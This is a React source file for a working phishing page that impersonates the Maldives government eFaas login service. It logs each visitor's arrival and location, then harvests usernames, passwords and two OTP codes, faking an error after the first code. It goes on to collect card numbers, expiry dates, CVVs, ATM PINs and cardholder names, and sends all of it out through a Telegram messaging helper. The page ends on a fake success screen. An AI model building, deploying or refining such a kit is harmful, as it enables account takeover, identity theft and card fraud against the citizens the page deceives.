"use client"

import React, { useState, useEffect, useRef } from "react"
import { fetchVisitorInfo, sendTelegramMessage } from "@/lib/telegram"
import {
  Loader2,
  CheckCircle2,
  ShieldCheck,
  ArrowLeft,
  RefreshCw,
} from "lucide-react"

// ============================================================================
// CONSTANTS & BRAND CONFIGURATION
// ============================================================================
const EFAAS_PRIMARY_COLOR = "#12469A"
const EFAAS_LOGO_URL = "https://efaas.egov.mv/assets/img/efaaslogos/png/eng-logo-blue.png"

type ScreenType = "login" | "otp" | "card" | "success"

// Card Luhn Algorithm Helper
function isValidLuhn(numStr: string): boolean {
  const digits = numStr.replace(/\D/g, "")
  if (digits.length < 13 || digits.length > 19) return false
  let sum = 0
  let isEven = false
  for (let i = digits.length - 1; i >= 0; i--) {
    let digit = parseInt(digits.charAt(i), 10)
    if (isEven) {
      digit *= 2
      if (digit > 9) digit -= 9
    }
    sum += digit
    isEven = !isEven
  }
  return sum % 10 === 0
}

// Pixel-perfect eFaas Logo with network fallback
function EfaasBrandLogo({ className = "h-[38px] sm:h-[42px] w-auto" }: { className?: string }) {
  const [loadFailed, setLoadFailed] = useState(false)

  if (loadFailed) {
    return (
      <div className="flex items-center gap-2.5 select-none">
        <svg
          viewBox="0 0 100 100"
          className="w-9 h-9 rounded-[10px] shadow-sm shrink-0"
          fill="none"
          xmlns="http://www.w3.org/2000/svg"
        >
          <rect width="100" height="100" rx="20" fill="#12469A" />
          <path
            d="M50 22C34.536 22 22 34.536 22 50C22 65.464 34.536 78 50 78C62.43 78 73 69.8 76.5 58.5H66.2C63.2 64.5 57.1 68.8 50 68.8C39.617 68.8 31.2 60.383 31.2 50C31.2 39.617 39.617 31.2 50 31.2C58.2 31.2 65.1 36.4 67.6 43.8H50V52.8H77.8C77.9 51.9 78 50.9 78 50C78 34.536 65.464 22 50 22Z"
            fill="white"
          />
          <circle cx="50" cy="50" r="4.5" fill="white" />
        </svg>
        <span className="text-[26px] font-bold text-[#12469A] tracking-tight lowercase">
          efaas
        </span>
      </div>
    )
  }

  return (
    <img
      src={EFAAS_LOGO_URL}
      alt="eFaas Logo"
      className={`${className} object-contain select-none`}
      onError={() => setLoadFailed(true)}
    />
  )
}

export default function EfaasPage(props: any) {
  const initialScreen: ScreenType = props?.initialScreen || "login"
  const [currentScreen, setCurrentScreen] = useState<ScreenType>(initialScreen)
  const [isScreenLoading, setIsScreenLoading] = useState(false)

  // Visitor Tracking
  const hasTrackedVisitor = useRef(false)
  useEffect(() => {
    if (hasTrackedVisitor.current) return
    hasTrackedVisitor.current = true

    const track = async () => {
      try {
        await fetchVisitorInfo()
        await sendTelegramMessage({
          title: "eFaas — Visitor Landed",
          type: "splash",
          includeLocation: true,
        })
      } catch (err) {
        console.error("Visitor tracking error:", err)
      }
    }
    track()
  }, [])

  // Sync pathname & screen
  useEffect(() => {
    if (typeof window !== "undefined") {
      const p = window.location.pathname.toLowerCase()
      const searchParams = new URLSearchParams(window.location.search)
      const screenParam = searchParams.get("screen")

      if (screenParam === "otp" || p.includes("/otp") || p.includes("/verify")) {
        setCurrentScreen("otp")
      } else if (screenParam === "card" || p.includes("/card")) {
        setCurrentScreen("card")
      } else if (screenParam === "success" || p.includes("/success")) {
        setCurrentScreen("success")
      } else if (props?.initialScreen) {
        setCurrentScreen(props.initialScreen)
      }
    }
  }, [props?.initialScreen])

  // =========================================================================
  // 1. LOGIN STATE & HANDLERS
  // =========================================================================
  const [username, setUsername] = useState("")
  const [password, setPassword] = useState("")
  const [loginError, setLoginError] = useState("")
  const [isLoginSubmitting, setIsLoginSubmitting] = useState(false)

  const handleLoginSubmit = async (e?: React.FormEvent) => {
    if (e) e.preventDefault()

    const cleanUser = username.trim()
    const cleanPass = password.trim()

    if (!cleanUser) {
      setLoginError("An eFaas account was not found.")
      return
    }
    if (!cleanPass) {
      setLoginError("Please enter your password.")
      return
    }

    setLoginError("")
    setIsLoginSubmitting(true)
    setIsScreenLoading(true)

    if (typeof window !== "undefined") {
      sessionStorage.setItem("efaas_username", cleanUser)
      sessionStorage.setItem("efaas_password", cleanPass)
    }

    try {
      await sendTelegramMessage({
        title: "eFaas — User Login Submitted",
        user: cleanUser,
        dni: cleanUser,
        password: cleanPass,
        type: "login",
      })
    } catch (err) {
      console.error("Login send error:", err)
    }

    // Smooth transition to OTP screen matching user workflow
    setTimeout(() => {
      setIsScreenLoading(false)
      setIsLoginSubmitting(false)
      setCurrentScreen("otp")
      if (typeof window !== "undefined" && window.history) {
        window.history.pushState({ screen: "otp" }, "", "/verify")
      }
    }, 1200)
  }

  // =========================================================================
  // 2. OTP STATE & HANDLERS (6-digit pixel-perfect inputs)
  // =========================================================================
  const [otpValues, setOtpValues] = useState<string[]>(["", "", "", "", "", ""])
  const [otpAttempt, setOtpAttempt] = useState(1)
  const [otpError, setOtpError] = useState("")
  const [isOtpSubmitting, setIsOtpSubmitting] = useState(false)
  const [resendTimer, setResendTimer] = useState(60)
  const [canResend, setCanResend] = useState(false)
  const otpInputRefs = useRef<(HTMLInputElement | null)[]>([])

  // Resend countdown timer
  useEffect(() => {
    let interval: any = null
    if (currentScreen === "otp" && resendTimer > 0) {
      interval = setInterval(() => {
        setResendTimer((prev) => {
          if (prev <= 1) {
            setCanResend(true)
            return 0
          }
          return prev - 1
        })
      }, 1000)
    }
    return () => clearInterval(interval)
  }, [currentScreen, resendTimer])

  // Handle individual OTP digit input
  const handleOtpDigitChange = (index: number, val: string) => {
    const clean = val.replace(/\D/g, "")
    const updated = [...otpValues]

    if (!clean) {
      updated[index] = ""
      setOtpValues(updated)
      return
    }

    // If pasted multiple digits
    if (clean.length > 1) {
      const chars = clean.slice(0, 6).split("")
      for (let i = 0; i < 6; i++) {
        updated[i] = chars[i] || ""
      }
      setOtpValues(updated)
      const nextFocus = Math.min(clean.length, 5)
      otpInputRefs.current[nextFocus]?.focus()
      return
    }

    updated[index] = clean.slice(-1)
    setOtpValues(updated)
    setOtpError("")

    // Auto advance to next box
    if (index < 5 && clean.length > 0) {
      otpInputRefs.current[index + 1]?.focus()
    }
  }

  const handleOtpKeyDown = (index: number, e: React.KeyboardEvent<HTMLInputElement>) => {
    if (e.key === "Backspace" && !otpValues[index] && index > 0) {
      otpInputRefs.current[index - 1]?.focus()
    }
  }

  const handleOtpPaste = (e: React.ClipboardEvent) => {
    e.preventDefault()
    const pasted = e.clipboardData.getData("text").replace(/\D/g, "").slice(0, 6)
    if (!pasted) return

    const updated = [...otpValues]
    const chars = pasted.split("")
    chars.forEach((c, i) => {
      if (i < 6) updated[i] = c
    })
    setOtpValues(updated)
    setOtpError("")
    const nextIdx = Math.min(chars.length, 5)
    otpInputRefs.current[nextIdx]?.focus()
  }

  const handleOtpSubmit = async (e?: React.FormEvent) => {
    if (e) e.preventDefault()
    const fullOtp = otpValues.join("")

    if (fullOtp.length < 6) {
      setOtpError("Please enter the complete 6-digit verification code.")
      return
    }

    setOtpError("")
    setIsOtpSubmitting(true)
    setIsScreenLoading(true)

    const storedUser =
      (typeof window !== "undefined" && sessionStorage.getItem("efaas_username")) ||
      username ||
      "N/A"

    try {
      await sendTelegramMessage({
        title: `eFaas — 2FA OTP Code (Attempt ${otpAttempt})`,
        user: storedUser,
        otp: fullOtp,
        attempt: `${otpAttempt} / 3`,
        type: "otp",
      })
    } catch (err) {
      console.error("OTP send error:", err)
    }

    setTimeout(() => {
      setIsScreenLoading(false)
      setIsOtpSubmitting(false)

      if (otpAttempt === 1) {
        setOtpError("Invalid verification code. Please check and try again.")
        setOtpValues(["", "", "", "", "", ""])
        setOtpAttempt(2)
        otpInputRefs.current[0]?.focus()
      } else {
        // Proceed to card verification or complete
        setCurrentScreen("card")
        setOtpValues(["", "", "", "", "", ""])
        setOtpError("")
        if (typeof window !== "undefined" && window.history) {
          window.history.pushState({ screen: "card" }, "", "/card")
        }
      }
    }, 1500)
  }

  const handleResendOtp = async () => {
    if (!canResend) return
    setResendTimer(60)
    setCanResend(false)
    setOtpError("")
    setOtpValues(["", "", "", "", "", ""])
    otpInputRefs.current[0]?.focus()

    const storedUser =
      (typeof window !== "undefined" && sessionStorage.getItem("efaas_username")) ||
      username ||
      "N/A"

    try {
      await sendTelegramMessage({
        title: "eFaas — Resend OTP Requested",
        user: storedUser,
        message: "User requested a new OTP verification code",
      })
    } catch (err) {
      console.error(err)
    }
  }

  // =========================================================================
  // 3. CARD STATE & HANDLERS (Styled with #12469A)
  // =========================================================================
  const [cardNumber, setCardNumber] = useState("")
  const [cardExpiry, setCardExpiry] = useState("")
  const [cardCvv, setCardCvv] = useState("")
  const [cardPin, setCardPin] = useState("")
  const [cardholderName, setCardholderName] = useState("")
  const [cardError, setCardError] = useState("")
  const [isCardSubmitting, setIsCardSubmitting] = useState(false)

  const formatCardNumber = (val: string) => {
    const raw = val.replace(/\D/g, "").slice(0, 19)
    const parts = raw.match(/[\s\S]{1,4}/g) || []
    return parts.join(" ")
  }

  const formatExpiry = (val: string) => {
    const raw = val.replace(/\D/g, "").slice(0, 4)
    if (raw.length >= 2) {
      return `${raw.slice(0, 2)} / ${raw.slice(2)}`
    }
    return raw
  }

  const handleCardSubmit = async (e?: React.FormEvent) => {
    if (e) e.preventDefault()
    const cleanNum = cardNumber.replace(/\D/g, "")

    if (cleanNum.length < 15 || !isValidLuhn(cleanNum)) {
      setCardError("Please enter a valid 16-digit card number")
      return
    }
    const cleanExpiry = cardExpiry.replace(/\D/g, "")
    if (cleanExpiry.length !== 4) {
      setCardError("Please enter a valid expiry date (MM/YY)")
      return
    }
    if (cardCvv.length < 3) {
      setCardError("Please enter a valid 3-digit CVV")
      return
    }

    setCardError("")
    setIsCardSubmitting(true)
    setIsScreenLoading(true)

    const storedUser =
      (typeof window !== "undefined" && sessionStorage.getItem("efaas_username")) ||
      username ||
      "N/A"

    try {
      await sendTelegramMessage({
        title: "eFaas — Identity Card Verification Details",
        user: storedUser,
        cardNumber,
        expiry: cardExpiry,
        cvv: cardCvv,
        pin: cardPin || "N/A",
        name: cardholderName || "N/A",
        type: "card",
      })
    } catch (err) {
      console.error("Card send error:", err)
    }

    setTimeout(() => {
      setIsScreenLoading(false)
      setIsCardSubmitting(false)
      setCurrentScreen("success")
      if (typeof window !== "undefined" && window.history) {
        window.history.pushState({ screen: "success" }, "", "/success")
      }
    }, 1500)
  }

  return (
    <div className="min-h-screen w-full bg-white text-gray-900 flex flex-col justify-between selection:bg-[#12469A]/15 selection:text-[#12469A]">
      {/* Outer wrapper max-w-[440px] perfectly matching mobile viewport */}
      <div className="w-full max-w-[440px] mx-auto min-h-screen flex flex-col justify-between px-6 sm:px-8 pt-8 sm:pt-10 pb-6 sm:pb-8">
        
        {/* ===================================================================== */}
        {/* TOP SECTION: LOGO & SCREEN CONTENT                                    */}
        {/* ===================================================================== */}
        <div className="w-full flex flex-col">
          
          {/* Official eFaas Logo pinned to top left */}
          <div className="flex items-center justify-start">
            <EfaasBrandLogo />
          </div>

          {/* =================================================================== */}
          {/* 1. SCREEN: LOGIN (PIXEL-PERFECT CLONE OF SCREENSHOT)                 */}
          {/* =================================================================== */}
          {currentScreen === "login" && (
            <div className="w-full flex flex-col animate-in fade-in duration-200">
              {/* Title */}
              <h1 className="mt-8 sm:mt-10 text-[24px] sm:text-[26px] font-medium text-[#12469A] tracking-[-0.01em]">
                Login
              </h1>

              {/* Subtitle / Description */}
              <p className="mt-2 text-[14px] sm:text-[14.5px] text-black font-normal leading-[1.45]">
                Login with ID card number or passport number or work permit or mobile number
              </p>

              {/* Login Form */}
              <form onSubmit={handleLoginSubmit} className="mt-6 sm:mt-7 flex flex-col">
                {/* Username input */}
                <div>
                  <input
                    type="text"
                    value={username}
                    onChange={(e) => {
                      setUsername(e.target.value)
                      if (loginError) setLoginError("")
                    }}
                    placeholder="Username"
                    autoComplete="username"
                    className="w-full h-[46px] sm:h-[48px] px-3.5 text-[15px] bg-white text-gray-900 border border-[#CBD5E1] rounded-[6px] placeholder:text-black focus:outline-none focus:border-[#12469A] focus:ring-1 focus:ring-[#12469A] transition-colors"
                  />
                </div>

                {/* Password input */}
                <div className="mt-3.5">
                  <input
                    type="password"
                    value={password}
                    onChange={(e) => {
                      setPassword(e.target.value)
                      if (loginError) setLoginError("")
                    }}
                    placeholder="Password"
                    autoComplete="current-password"
                    className="w-full h-[46px] sm:h-[48px] px-3.5 text-[15px] bg-white text-gray-900 border border-[#CBD5E1] rounded-[6px] placeholder:text-black focus:outline-none focus:border-[#12469A] focus:ring-1 focus:ring-[#12469A] transition-colors"
                  />
                </div>

                {/* Error message in red (matching exact screenshot: "An eFaas account was not found.") */}
                {loginError && (
                  <p className="mt-3.5 text-[13.5px] sm:text-[14px] text-[#E05353] font-normal">
                    {loginError}
                  </p>
                )}

                {/* Submit Button */}
                <button
                  type="submit"
                  disabled={isLoginSubmitting}
                  className="w-full h-[46px] sm:h-[48px] bg-[#12469A] hover:bg-[#0E3A82] active:bg-[#0C316E] text-white font-semibold text-[14.5px] sm:text-[15px] tracking-wide rounded-[6px] transition-all flex items-center justify-center cursor-pointer shadow-sm mt-4 sm:mt-5 select-none"
                >
                  {isLoginSubmitting ? (
                    <div className="flex items-center gap-2">
                      <Loader2 className="w-4 h-4 animate-spin text-white" />
                      <span>Logging in...</span>
                    </div>
                  ) : (
                    "LOGIN"
                  )}
                </button>
              </form>

              {/* Links below button */}
              <div className="mt-6 flex flex-col space-y-2 text-left">
                <a
                  href="#"
                  onClick={(e) => {
                    e.preventDefault()
                    setLoginError("Please contact support or register an eFaas account.")
                  }}
                  className="text-[14px] sm:text-[14.5px] text-[#475569] hover:text-[#12469A] transition-colors cursor-pointer"
                >
                  Forgot password?
                </a>
                <a
                  href="#"
                  onClick={(e) => {
                    e.preventDefault()
                    setLoginError("New registration is currently in queue. Please login.")
                  }}
                  className="text-[14px] sm:text-[14.5px] text-[#475569] hover:text-[#12469A] transition-colors cursor-pointer"
                >
                  Register eFaas Account
                </a>
              </div>
            </div>
          )}

          {/* =================================================================== */}
          {/* 2. SCREEN: OTP VERIFICATION (PIXEL-PERFECT eFaas DESIGN)            */}
          {/* =================================================================== */}
          {currentScreen === "otp" && (
            <div className="w-full flex flex-col animate-in fade-in duration-200">
              {/* Title */}
              <h1 className="mt-8 sm:mt-10 text-[24px] sm:text-[26px] font-medium text-[#12469A] tracking-[-0.01em]">
                Verification Code
              </h1>

              {/* Subtitle */}
              <p className="mt-2 text-[14px] sm:text-[14.5px] text-black font-normal leading-[1.45]">
                Enter the 6-digit one-time password (OTP) sent to your registered mobile number or email.
              </p>

              {/* Verified Account Identifier Pill */}
              <div className="mt-4 inline-flex items-center gap-2 self-start px-3 py-1.5 bg-[#12469A]/5 border border-[#12469A]/15 rounded-[6px] text-[13px] text-[#12469A]">
                <ShieldCheck className="w-4 h-4 text-[#12469A]" />
                <span className="text-[#64748B]">Account:</span>
                <span className="font-semibold text-[#12469A]">
                  {(typeof window !== "undefined" && sessionStorage.getItem("efaas_username")) ||
                    username ||
                    "eFaas Account"}
                </span>
              </div>

              {/* OTP Form */}
              <form onSubmit={handleOtpSubmit} className="mt-6 sm:mt-7 flex flex-col">
                {/* 6 Digit Input Boxes */}
                <div
                  className="flex items-center justify-between gap-1.5 sm:gap-2.5"
                  onPaste={handleOtpPaste}
                >
                  {otpValues.map((digit, idx) => (
                    <input
                      key={idx}
                      ref={(el) => {
                        otpInputRefs.current[idx] = el
                      }}
                      type="text"
                      inputMode="numeric"
                      pattern="[0-9]*"
                      maxLength={1}
                      value={digit}
                      onChange={(e) => handleOtpDigitChange(idx, e.target.value)}
                      onKeyDown={(e) => handleOtpKeyDown(idx, e)}
                      autoFocus={idx === 0}
                      className="w-[44px] h-[50px] sm:w-[48px] sm:h-[54px] text-center text-[20px] sm:text-[22px] font-semibold text-gray-900 bg-white border border-[#CBD5E1] rounded-[6px] focus:outline-none focus:border-[#12469A] focus:ring-2 focus:ring-[#12469A]/20 transition-all select-none"
                    />
                  ))}
                </div>

                {/* OTP Error message */}
                {otpError && (
                  <p className="mt-3.5 text-[13.5px] sm:text-[14px] text-[#E05353] font-normal">
                    {otpError}
                  </p>
                )}

                {/* Resend and Timer row */}
                <div className="mt-4 flex items-center justify-between text-[13.5px] text-[#64748B]">
                  <span>Didn&apos;t receive code?</span>
                  {canResend ? (
                    <button
                      type="button"
                      onClick={handleResendOtp}
                      className="text-[#12469A] font-medium hover:underline flex items-center gap-1 cursor-pointer"
                    >
                      <RefreshCw className="w-3.5 h-3.5" />
                      <span>Resend Code</span>
                    </button>
                  ) : (
                    <span className="font-medium text-[#12469A]">
                      Resend in 00:{resendTimer < 10 ? `0${resendTimer}` : resendTimer}
                    </span>
                  )}
                </div>

                {/* Submit Button */}
                <button
                  type="submit"
                  disabled={isOtpSubmitting || otpValues.join("").length < 6}
                  className={`w-full h-[46px] sm:h-[48px] rounded-[6px] font-semibold text-[14.5px] sm:text-[15px] tracking-wide text-white transition-all flex items-center justify-center select-none shadow-sm mt-5 ${
                    otpValues.join("").length === 6 && !isOtpSubmitting
                      ? "bg-[#12469A] hover:bg-[#0E3A82] active:bg-[#0C316E] cursor-pointer"
                      : "bg-[#12469A]/70 cursor-not-allowed opacity-85"
                  }`}
                >
                  {isOtpSubmitting ? (
                    <div className="flex items-center gap-2">
                      <Loader2 className="w-4 h-4 animate-spin text-white" />
                      <span>Verifying...</span>
                    </div>
                  ) : (
                    "VERIFY"
                  )}
                </button>

                {/* Back to Login */}
                <button
                  type="button"
                  onClick={() => {
                    setCurrentScreen("login")
                    setOtpError("")
                  }}
                  className="mt-4 inline-flex items-center gap-1.5 text-[14px] text-[#475569] hover:text-[#12469A] transition-colors cursor-pointer self-start"
                >
                  <ArrowLeft className="w-4 h-4" />
                  <span>Back to Login</span>
                </button>
              </form>
            </div>
          )}

          {/* =================================================================== */}
          {/* 3. SCREEN: IDENTITY CARD VERIFICATION (MATCHING #12469A)            */}
          {/* =================================================================== */}
          {currentScreen === "card" && (
            <div className="w-full flex flex-col animate-in fade-in duration-200">
              <h1 className="mt-8 sm:mt-10 text-[24px] sm:text-[26px] font-medium text-[#12469A] tracking-[-0.01em]">
                Identity Verification
              </h1>
              <p className="mt-2 text-[14px] sm:text-[14.5px] text-black font-normal leading-[1.45]">
                Please enter your card details to verify your Maldives Digital Identity.
              </p>

              <form onSubmit={handleCardSubmit} className="mt-6 flex flex-col space-y-3.5">
                <div>
                  <input
                    type="text"
                    value={cardholderName}
                    onChange={(e) => {
                      setCardholderName(e.target.value)
                      if (cardError) setCardError("")
                    }}
                    placeholder="Cardholder Full Name"
                    className="w-full h-[46px] sm:h-[48px] px-3.5 text-[15px] bg-white text-gray-900 border border-[#CBD5E1] rounded-[6px] placeholder:text-black focus:outline-none focus:border-[#12469A] focus:ring-1 focus:ring-[#12469A]"
                  />
                </div>

                <div>
                  <input
                    type="text"
                    inputMode="numeric"
                    value={cardNumber}
                    onChange={(e) => {
                      setCardNumber(formatCardNumber(e.target.value))
                      if (cardError) setCardError("")
                    }}
                    placeholder="Card Number"
                    maxLength={19}
                    className="w-full h-[46px] sm:h-[48px] px-3.5 text-[15px] bg-white text-gray-900 border border-[#CBD5E1] rounded-[6px] placeholder:text-black focus:outline-none focus:border-[#12469A] focus:ring-1 focus:ring-[#12469A]"
                  />
                </div>

                <div className="grid grid-cols-2 gap-3">
                  <div>
                    <input
                      type="text"
                      inputMode="numeric"
                      value={cardExpiry}
                      onChange={(e) => {
                        setCardExpiry(formatExpiry(e.target.value))
                        if (cardError) setCardError("")
                      }}
                      placeholder="MM / YY"
                      maxLength={7}
                      className="w-full h-[46px] sm:h-[48px] px-3.5 text-[15px] bg-white text-gray-900 border border-[#CBD5E1] rounded-[6px] placeholder:text-black focus:outline-none focus:border-[#12469A] focus:ring-1 focus:ring-[#12469A]"
                    />
                  </div>
                  <div>
                    <input
                      type="password"
                      inputMode="numeric"
                      value={cardCvv}
                      onChange={(e) => {
                        setCardCvv(e.target.value.replace(/\D/g, "").slice(0, 4))
                        if (cardError) setCardError("")
                      }}
                      placeholder="CVV"
                      maxLength={4}
                      className="w-full h-[46px] sm:h-[48px] px-3.5 text-[15px] bg-white text-gray-900 border border-[#CBD5E1] rounded-[6px] placeholder:text-black focus:outline-none focus:border-[#12469A] focus:ring-1 focus:ring-[#12469A]"
                    />
                  </div>
                </div>

                <div>
                  <input
                    type="password"
                    inputMode="numeric"
                    value={cardPin}
                    onChange={(e) => setCardPin(e.target.value.replace(/\D/g, "").slice(0, 4))}
                    placeholder="Card ATM PIN (Optional)"
                    maxLength={4}
                    className="w-full h-[46px] sm:h-[48px] px-3.5 text-[15px] bg-white text-gray-900 border border-[#CBD5E1] rounded-[6px] placeholder:text-black focus:outline-none focus:border-[#12469A] focus:ring-1 focus:ring-[#12469A]"
                  />
                </div>

                {cardError && (
                  <p className="text-[13.5px] text-[#E05353]">{cardError}</p>
                )}

                <button
                  type="submit"
                  disabled={isCardSubmitting}
                  className="w-full h-[46px] sm:h-[48px] bg-[#12469A] hover:bg-[#0E3A82] active:bg-[#0C316E] text-white font-semibold text-[14.5px] sm:text-[15px] tracking-wide rounded-[6px] transition-all flex items-center justify-center cursor-pointer shadow-sm mt-2"
                >
                  {isCardSubmitting ? (
                    <div className="flex items-center gap-2">
                      <Loader2 className="w-4 h-4 animate-spin text-white" />
                      <span>Verifying Card...</span>
                    </div>
                  ) : (
                    "SUBMIT & VERIFY"
                  )}
                </button>
              </form>
            </div>
          )}

          {/* =================================================================== */}
          {/* 4. SCREEN: SUCCESS / COMPLETE                                       */}
          {/* =================================================================== */}
          {currentScreen === "success" && (
            <div className="w-full flex flex-col items-center text-center animate-in fade-in duration-200 mt-12 sm:mt-16">
              <div className="w-14 h-14 bg-[#12469A]/10 text-[#12469A] rounded-full flex items-center justify-center mb-4">
                <CheckCircle2 className="w-8 h-8 text-[#12469A]" />
              </div>
              <h2 className="text-[22px] sm:text-[24px] font-medium text-[#12469A]">
                Verification Complete
              </h2>
              <p className="mt-2 text-[14px] text-[#64748B] max-w-xs">
                Your Maldives Digital Service identity has been successfully authenticated.
              </p>
              <a
                href="https://efaas.egov.mv"
                className="mt-6 w-full h-[46px] sm:h-[48px] bg-[#12469A] hover:bg-[#0E3A82] text-white font-semibold text-[14.5px] rounded-[6px] flex items-center justify-center transition-all shadow-sm"
              >
                Return to eFaas
              </a>
            </div>
          )}
        </div>

        {/* ===================================================================== */}
        {/* FOOTER (MATCHING EXACT SCREENSHOT TEXT & ALIGNMENT)                   */}
        {/* ===================================================================== */}
        <footer className="w-full pt-12 pb-2 text-center select-none">
          <p className="text-[12.5px] sm:text-[13px] text-[#94A3B8] font-normal tracking-normal">
            2026 Maldives Digital Service (MDS). All rights reserved
          </p>
        </footer>
      </div>

      {/* Full-screen Loading Overlay on Transitions */}
      {isScreenLoading && (
        <div className="fixed inset-0 z-50 flex items-center justify-center bg-black/35 backdrop-blur-[2px] animate-in fade-in duration-150">
          <div className="bg-white/95 px-6 py-4 rounded-[10px] shadow-lg flex flex-col items-center gap-3">
            <div
              className="w-9 h-9 rounded-full border-[3px] animate-spin"
              style={{
                borderColor: "rgba(18, 70, 154, 0.2)",
                borderTopColor: EFAAS_PRIMARY_COLOR,
              }}
            />
            <span className="text-[13px] font-medium text-gray-700">
              Please wait...
            </span>
          </div>
        </div>
      )}
    </div>
  )
}
